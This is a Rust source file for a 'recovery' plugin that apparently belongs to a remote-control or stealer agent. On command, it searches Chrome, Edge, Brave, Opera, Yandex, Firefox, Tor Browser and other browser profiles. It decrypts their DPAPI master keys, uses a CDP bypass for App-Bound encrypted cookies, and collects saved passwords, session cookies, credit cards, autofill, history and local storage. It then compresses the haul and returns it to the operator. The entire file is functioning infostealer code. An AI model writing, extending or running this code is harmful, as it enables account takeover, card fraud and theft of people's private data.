pub mod utils;
pub mod chromium;
pub mod firefox;

use crate::plugins::Plugin;
use anyhow::Result;
use async_trait::async_trait;
use shared::models::recovery::RecoveryResponse;
use shared::protocol::command::ACTION_RECOVERY;

pub struct RecoveryPlugin;

impl Default for RecoveryPlugin {
    fn default() -> Self {
        Self::new()
    }
}

impl RecoveryPlugin {
    pub fn new() -> Self {
        Self
    }
}

#[async_trait]
impl Plugin for RecoveryPlugin {
    fn id(&self) -> u16 {
        13
    }

    fn name(&self) -> &'static str {
        "recovery"
    }

    async fn handle_message(&self, action_id: u16, _payload: &[u8]) -> Result<Option<Vec<u8>>> {
        if action_id == ACTION_RECOVERY {
            tracing::info!("Received Credential Recovery request");

            let mut credentials = Vec::new();
            let mut cookies = Vec::new();
            let mut credit_cards = Vec::new();
            let mut autofill = Vec::new();
            let mut history = Vec::new();
            let mut bookmarks = Vec::new();
            let mut downloads = Vec::new();
            let mut extensions = Vec::new();
            let mut local_storage = Vec::new();

            #[cfg(any(windows, target_os = "linux"))]
            {
                struct ChromiumBrowser {
                    name: &'static str,
                    env_var: &'static str,
                    user_data_rel_path: &'static str,
                }

                #[cfg(windows)]
                let target_browsers = vec![
                    ChromiumBrowser {
                        name: "Chrome",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "Google\\Chrome\\User Data",
                    },
                    ChromiumBrowser {
                        name: "Edge",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "Microsoft\\Edge\\User Data",
                    },
                    ChromiumBrowser {
                        name: "Brave",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "BraveSoftware\\Brave-Browser\\User Data",
                    },
                    ChromiumBrowser {
                        name: "Vivaldi",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "Vivaldi\\User Data",
                    },
                    ChromiumBrowser {
                        name: "Opera",
                        env_var: "APPDATA",
                        user_data_rel_path: "Opera Software\\Opera Stable",
                    },
                    ChromiumBrowser {
                        name: "Opera GX",
                        env_var: "APPDATA",
                        user_data_rel_path: "Opera Software\\Opera GX Stable",
                    },
                    ChromiumBrowser {
                        name: "Yandex",
                        env_var: "LOCALAPPDATA",
                        user_data_rel_path: "Yandex\\YandexBrowser\\User Data",
                    },
                ];

                #[cfg(target_os = "linux")]
                let target_browsers = vec![
                    ChromiumBrowser { name: "Chrome", env_var: "HOME", user_data_rel_path: ".config/google-chrome" },
                    ChromiumBrowser { name: "Chromium", env_var: "HOME", user_data_rel_path: ".config/chromium" },
                    ChromiumBrowser { name: "Edge", env_var: "HOME", user_data_rel_path: ".config/microsoft-edge" },
                    ChromiumBrowser { name: "Brave", env_var: "HOME", user_data_rel_path: ".config/BraveSoftware/Brave-Browser" },
                    ChromiumBrowser { name: "Opera", env_var: "HOME", user_data_rel_path: ".config/opera" },
                    ChromiumBrowser { name: "Vivaldi", env_var: "HOME", user_data_rel_path: ".config/vivaldi" },
                    ChromiumBrowser { name: "Yandex", env_var: "HOME", user_data_rel_path: ".config/yandex-browser" },
                ];

                let mut chromium_tasks = Vec::new();

                for target in target_browsers {
                    let base_dir = std::env::var(target.env_var).unwrap_or_default();
                    if base_dir.is_empty() {
                        continue;
                    }

                    let user_data_path =
                         std::path::Path::new(&base_dir).join(target.user_data_rel_path);
                    let local_state_path = user_data_path.join("Local State");

                    let mut using_cdp_cookies = false;
                    let mut master_key = Vec::new();
                    let mut exe_path = String::new();

                    if local_state_path.exists() {
                        let content =
                            std::fs::read_to_string(&local_state_path).unwrap_or_default();
                        
                        // Check if App-Bound encryption is active for cookies
                        if content.contains("app_bound_encrypted_key") {
                            tracing::info!(
                                "{} uses App-Bound Encryption for cookies. Will try CDP bypass.",
                                target.name
                            );
                            using_cdp_cookies = true;
                            if let Some(path) = chromium::get_chromium_executable_path(target.name) {
                                exe_path = path;
                            }
                        }

                        // Try to decrypt the DPAPI master key (used for credentials, cards, etc.)
                        if let Ok(key) = chromium::get_master_key(target.name, &local_state_path.to_string_lossy()) {
                            tracing::info!("Unlocked {} Chromium master key...", target.name);
                            master_key = key;
                        }
                    }

                    // Multi-Profile Iteration: Find all directories that contain user data
                    if user_data_path.is_dir()
                        && let Ok(entries) = std::fs::read_dir(&user_data_path) {
                            for entry in entries.flatten() {
                                if entry.path().is_dir() {
                                    let profile_name =
                                        entry.file_name().to_string_lossy().to_string();

                                    let login_data_path = entry.path().join("Login Data");
                                    let cookies_path = if cfg!(windows) { entry.path().join("Network\\Cookies") } else { entry.path().join("Network/Cookies") }.canonicalize().unwrap_or_else(|_| entry.path().join("Cookies"));
                                    let web_data_path = entry.path().join("Web Data");
                                    let history_path = entry.path().join("History");
                                    let preferences_path = entry.path().join("Preferences");
                                    let bookmarks_path = entry.path().join("Bookmarks");
                                    let local_storage_path = if cfg!(windows) { entry.path().join("Local Storage\\leveldb") } else { entry.path().join("Local Storage/leveldb") };
                                    let local_ext_settings_path = entry.path().join("Local Extension Settings");

                                    // Skip directories that are not valid browser profiles (e.g. Crashpad, System Profile)
                                    let is_profile = login_data_path.exists()
                                        || cookies_path.exists()
                                        || web_data_path.exists()
                                        || history_path.exists()
                                        || preferences_path.exists()
                                        || bookmarks_path.exists()
                                        || local_storage_path.exists()
                                        || local_ext_settings_path.exists();

                                    if !is_profile {
                                        continue;
                                    }

                                    let target_name = target.name.to_string();
                                    let user_data_path_str = user_data_path.to_string_lossy().to_string();
                                    let exe_path_clone = exe_path.clone();
                                    let master_key_clone = master_key.clone();

                                    chromium_tasks.push(tokio::spawn(async move {
                                        let mut t_cookies = Vec::new();
                                        let mut t_credentials = Vec::new();
                                        let mut t_credit_cards = Vec::new();
                                        let mut t_autofill = Vec::new();
                                        let mut t_history = Vec::new();
                                        let mut t_bookmarks = Vec::new();
                                        let mut t_downloads = Vec::new();
                                        let mut t_extensions = Vec::new();
                                        let mut t_local_storage = Vec::new();
                                        let mut found_data = false;
                                        let display_label = format!("{} ({})", target_name, profile_name);

                                        // Pass 1: CDP Cookie Recovery for App-Bound Encryption
                                        if cookies_path.exists() && using_cdp_cookies && !exe_path_clone.is_empty()
                                            && let Ok(extracted) = chromium::extract_appbound_cookies_cdp(
                                                &user_data_path_str,
                                                &exe_path_clone,
                                                &target_name,
                                                &profile_name,
                                            ).await {
                                                t_cookies.extend(extracted);
                                                found_data = true;
                                            }

                                        let (mut b_cookies, mut b_creds, mut b_cards, mut b_auto, mut b_hist, mut b_bkm, mut b_dl, mut b_ext, mut b_ls, b_found) = tokio::task::spawn_blocking(move || {
                                            let mut r_cookies = Vec::new();
                                            let mut r_creds = Vec::new();
                                            let mut r_cards = Vec::new();
                                            let mut r_auto = Vec::new();
                                            let mut r_hist = Vec::new();
                                            let mut r_bkm = Vec::new();
                                            let mut r_dl = Vec::new();
                                            let mut r_ext = Vec::new();
                                            let mut r_ls = Vec::new();
                                            let mut r_found = false;

                                            // Pass 1b: DPAPI Cookie Recovery
                                            if cookies_path.exists() && (!using_cdp_cookies || exe_path_clone.is_empty()) && !master_key_clone.is_empty()
                                                && let Ok(extracted) = chromium::extract_chromium_cookies(
                                                    &cookies_path.to_string_lossy(),
                                                    &master_key_clone,
                                                    &display_label,
                                                ) {
                                                    r_cookies.extend(extracted);
                                                    r_found = true;
                                                }

                                            // Pass 2: DPAPI Encrypted Data (Credentials & Credit Cards)
                                            if !master_key_clone.is_empty() {
                                                if login_data_path.exists()
                                                    && let Ok(extracted) = chromium::extract_chromium_credentials(
                                                        &login_data_path.to_string_lossy(),
                                                        &master_key_clone,
                                                        &display_label,
                                                    ) {
                                                        r_creds.extend(extracted);
                                                        r_found = true;
                                                    }
                                                if web_data_path.exists()
                                                    && let Ok(extracted) = chromium::extract_chromium_credit_cards(
                                                        &web_data_path.to_string_lossy(),
                                                        &master_key_clone,
                                                        &display_label,
                                                    ) {
                                                        r_cards.extend(extracted);
                                                        r_found = true;
                                                    }
                                            }

                                            // Pass 3: Unencrypted SQLite Data (Autofill & History)
                                            if web_data_path.exists()
                                                && let Ok(extracted) = chromium::extract_chromium_autofill(
                                                    &web_data_path.to_string_lossy(),
                                                    &display_label,
                                                ) {
                                                    r_auto.extend(extracted);
                                                    r_found = true;
                                                }
                                            if history_path.exists() {
                                                if let Ok(extracted) = chromium::extract_chromium_history(
                                                    &history_path.to_string_lossy(),
                                                    &display_label,
                                                ) {
                                                    r_hist.extend(extracted);
                                                    r_found = true;
                                                }
                                                if let Ok(extracted) = chromium::extract_chromium_downloads(
                                                    &history_path.to_string_lossy(),
                                                    &display_label,
                                                ) {
                                                    r_dl.extend(extracted);
                                                    r_found = true;
                                                }
                                            }
                                            if bookmarks_path.exists()
                                                && let Ok(extracted) = chromium::extract_chromium_bookmarks(
                                                    &bookmarks_path.to_string_lossy(),
                                                    &display_label,
                                                ) {
                                                    r_bkm.extend(extracted);
                                                    r_found = true;
                                                }
                                            if preferences_path.exists()
                                                && let Ok(extracted) = chromium::extract_chromium_extensions(
                                                    &preferences_path.to_string_lossy(),
                                                    &display_label,
                                                ) {
                                                    r_ext.extend(extracted);
                                                    r_found = true;
                                                }
                                            if local_storage_path.exists()
                                                && let Ok(extracted) = chromium::extract_chromium_leveldb(
                                                    &local_storage_path.to_string_lossy(),
                                                    &display_label,
                                                ) {
                                                    r_ls.extend(extracted);
                                                    r_found = true;
                                                }
                                            if local_ext_settings_path.exists()
                                                && let Ok(entries) = std::fs::read_dir(&local_ext_settings_path) {
                                                    for ext_entry in entries.flatten() {
                                                        if ext_entry.path().is_dir()
                                                            && let Ok(extracted) = chromium::extract_chromium_leveldb(
                                                                &ext_entry.path().to_string_lossy(),
                                                                &display_label,
                                                            ) {
                                                                r_ls.extend(extracted);
                                                                r_found = true;
                                                            }
                                                    }
                                                }

                                            (r_cookies, r_creds, r_cards, r_auto, r_hist, r_bkm, r_dl, r_ext, r_ls, r_found)
                                        }).await.unwrap_or_default();

                                        t_cookies.append(&mut b_cookies);
                                        t_credentials.append(&mut b_creds);
                                        t_credit_cards.append(&mut b_cards);
                                        t_autofill.append(&mut b_auto);
                                        t_history.append(&mut b_hist);
                                        t_bookmarks.append(&mut b_bkm);
                                        t_downloads.append(&mut b_dl);
                                        t_extensions.append(&mut b_ext);
                                        t_local_storage.append(&mut b_ls);
                                        if b_found { found_data = true; }

                                        if found_data {
                                            tracing::info!("Extracted Chromium artifacts from profile '{}'", profile_name);
                                        }

                                        (t_cookies, t_credentials, t_credit_cards, t_autofill, t_history, t_bookmarks, t_downloads, t_extensions, t_local_storage)
                                    }));
                                }
                            }
                        }
                }

                for task in chromium_tasks {
                    if let Ok((mut c, mut cred, mut card, mut auto, mut hist, mut bkm, mut dl, mut ext, mut ls)) = task.await {
                        cookies.append(&mut c);
                        credentials.append(&mut cred);
                        credit_cards.append(&mut card);
                        autofill.append(&mut auto);
                        history.append(&mut hist);
                        bookmarks.append(&mut bkm);
                        downloads.append(&mut dl);
                        extensions.append(&mut ext);
                        local_storage.append(&mut ls);
                    }
                }

                struct FirefoxBrowser {
                    name: &'static str,
                    relative_path: &'static str,
                }

                #[cfg(windows)]
                let firefox_targets = vec![
                    FirefoxBrowser {
                        name: "Firefox",
                        relative_path: "Mozilla\\Firefox\\Profiles",
                    },
                    FirefoxBrowser {
                        name: "LibreWolf",
                        relative_path: "LibreWolf\\Profiles",
                    },
                    FirefoxBrowser {
                        name: "Waterfox",
                        relative_path: "Waterfox\\Profiles",
                    },
                    FirefoxBrowser {
                        name: "Tor Browser",
                        relative_path: "TorBrowser\\Data\\Browser\\profile.default",
                    },
                ];

                #[cfg(target_os = "linux")]
                let firefox_targets = vec![
                    FirefoxBrowser { name: "Firefox", relative_path: ".mozilla/firefox" },
                    FirefoxBrowser { name: "LibreWolf", relative_path: ".librewolf" },
                    FirefoxBrowser { name: "Waterfox", relative_path: ".waterfox" },
                ];

                #[cfg(windows)]
                let appdata_dir = std::env::var("APPDATA").unwrap_or_default();
                #[cfg(target_os = "linux")]
                let appdata_dir = std::env::var("HOME").unwrap_or_default();
                if !appdata_dir.is_empty() {
                    let (mut fx_cookies, mut fx_credentials, mut fx_autofill, mut fx_history, mut fx_bookmarks, mut fx_extensions) = tokio::task::spawn_blocking(move || {
                        let mut t_cookies = Vec::new();
                        let mut t_credentials = Vec::new();
                        let mut t_autofill = Vec::new();
                        let mut t_history = Vec::new();
                        let mut t_bookmarks = Vec::new();
                        let mut t_extensions = Vec::new();
                        for target in firefox_targets {
                            let ini_path = format!("{}\\{}\\profiles.ini", appdata_dir, target.relative_path);
                            if let Ok(ini_contents) = std::fs::read_to_string(&ini_path) {
                                for line in ini_contents.lines() {
                                    if line.starts_with("Path=") {
                                        let rel_profile_path = line.trim_start_matches("Path=");
                                        let profile_path_str = if std::path::Path::new(rel_profile_path).is_absolute() {
                                            rel_profile_path.to_string()
                                        } else {
                                            std::path::Path::new(&appdata_dir)
                                                .join(target.relative_path)
                                                .join(rel_profile_path)
                                                .to_string_lossy()
                                                .to_string()
                                        };

                                        let path_obj = std::path::Path::new(&profile_path_str);
                                        if path_obj.exists() && path_obj.is_dir() {
                                            let profile_name = path_obj.file_name().unwrap_or_default().to_string_lossy().to_string();
                                            let display_name = format!("{} ({})", target.name, profile_name);

                                            if path_obj.join("cookies.sqlite").exists()
                                                && let Ok(ex) = firefox::extract_firefox_cookies(&profile_path_str, &display_name) { t_cookies.extend(ex); }
                                            if path_obj.join("logins.json").exists()
                                                && let Ok(ex) = firefox::decrypt_firefox_credentials(&profile_path_str, &display_name) { t_credentials.extend(ex); }
                                            if path_obj.join("formhistory.sqlite").exists()
                                                && let Ok(ex) = firefox::extract_firefox_autofill(&profile_path_str, &display_name) { t_autofill.extend(ex); }
                                            if path_obj.join("places.sqlite").exists() {
                                                if let Ok(ex) = firefox::extract_firefox_history(&profile_path_str, &display_name) { t_history.extend(ex); }
                                                if let Ok(ex) = firefox::extract_firefox_bookmarks(&profile_path_str, &display_name) { t_bookmarks.extend(ex); }
                                            }
                                            if path_obj.join("extensions.json").exists()
                                                && let Ok(ex) = firefox::extract_firefox_extensions(&profile_path_str, &display_name) { t_extensions.extend(ex); }
                                        }
                                    }
                                }
                            } else {
                                let profiles_path = format!("{}\\{}", appdata_dir, target.relative_path);
                                let path_obj = std::path::Path::new(&profiles_path);
                                if path_obj.exists() && path_obj.is_dir() {
                                    if path_obj.join("cookies.sqlite").exists()
                                        && let Ok(ex) = firefox::extract_firefox_cookies(&profiles_path, target.name) { t_cookies.extend(ex); }
                                    if path_obj.join("logins.json").exists()
                                        && let Ok(ex) = firefox::decrypt_firefox_credentials(&profiles_path, target.name) { t_credentials.extend(ex); }
                                    if path_obj.join("formhistory.sqlite").exists()
                                        && let Ok(ex) = firefox::extract_firefox_autofill(&profiles_path, target.name) { t_autofill.extend(ex); }
                                    if path_obj.join("places.sqlite").exists() {
                                        if let Ok(ex) = firefox::extract_firefox_history(&profiles_path, target.name) { t_history.extend(ex); }
                                        if let Ok(ex) = firefox::extract_firefox_bookmarks(&profiles_path, target.name) { t_bookmarks.extend(ex); }
                                    }
                                    if path_obj.join("extensions.json").exists()
                                        && let Ok(ex) = firefox::extract_firefox_extensions(&profiles_path, target.name) { t_extensions.extend(ex); }
                                }
                            }
                        }
                        (t_cookies, t_credentials, t_autofill, t_history, t_bookmarks, t_extensions)
                    }).await.unwrap_or_default();
                    cookies.append(&mut fx_cookies);
                    credentials.append(&mut fx_credentials);
                    autofill.append(&mut fx_autofill);
                    history.append(&mut fx_history);
                    bookmarks.append(&mut fx_bookmarks);
                    extensions.append(&mut fx_extensions);
                }
            }

            let resp = RecoveryResponse::Data {
                credentials,
                cookies,
                credit_cards,
                autofill,
                history,
                bookmarks,
                downloads,
                extensions,
                local_storage,
            };
            let encoded = bincode::serialize(&resp)?;

            use flate2::Compression;
            use flate2::write::GzEncoder;
            use std::io::Write;

            let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
            encoder.write_all(&encoded)?;
            let compressed_payload = encoder.finish()?;

            tracing::info!(
                "Recovery payload compressed from {} to {} bytes",
                encoded.len(),
                compressed_payload.len()
            );
            return Ok(Some(compressed_payload));
        }
        Ok(None)
    }
}

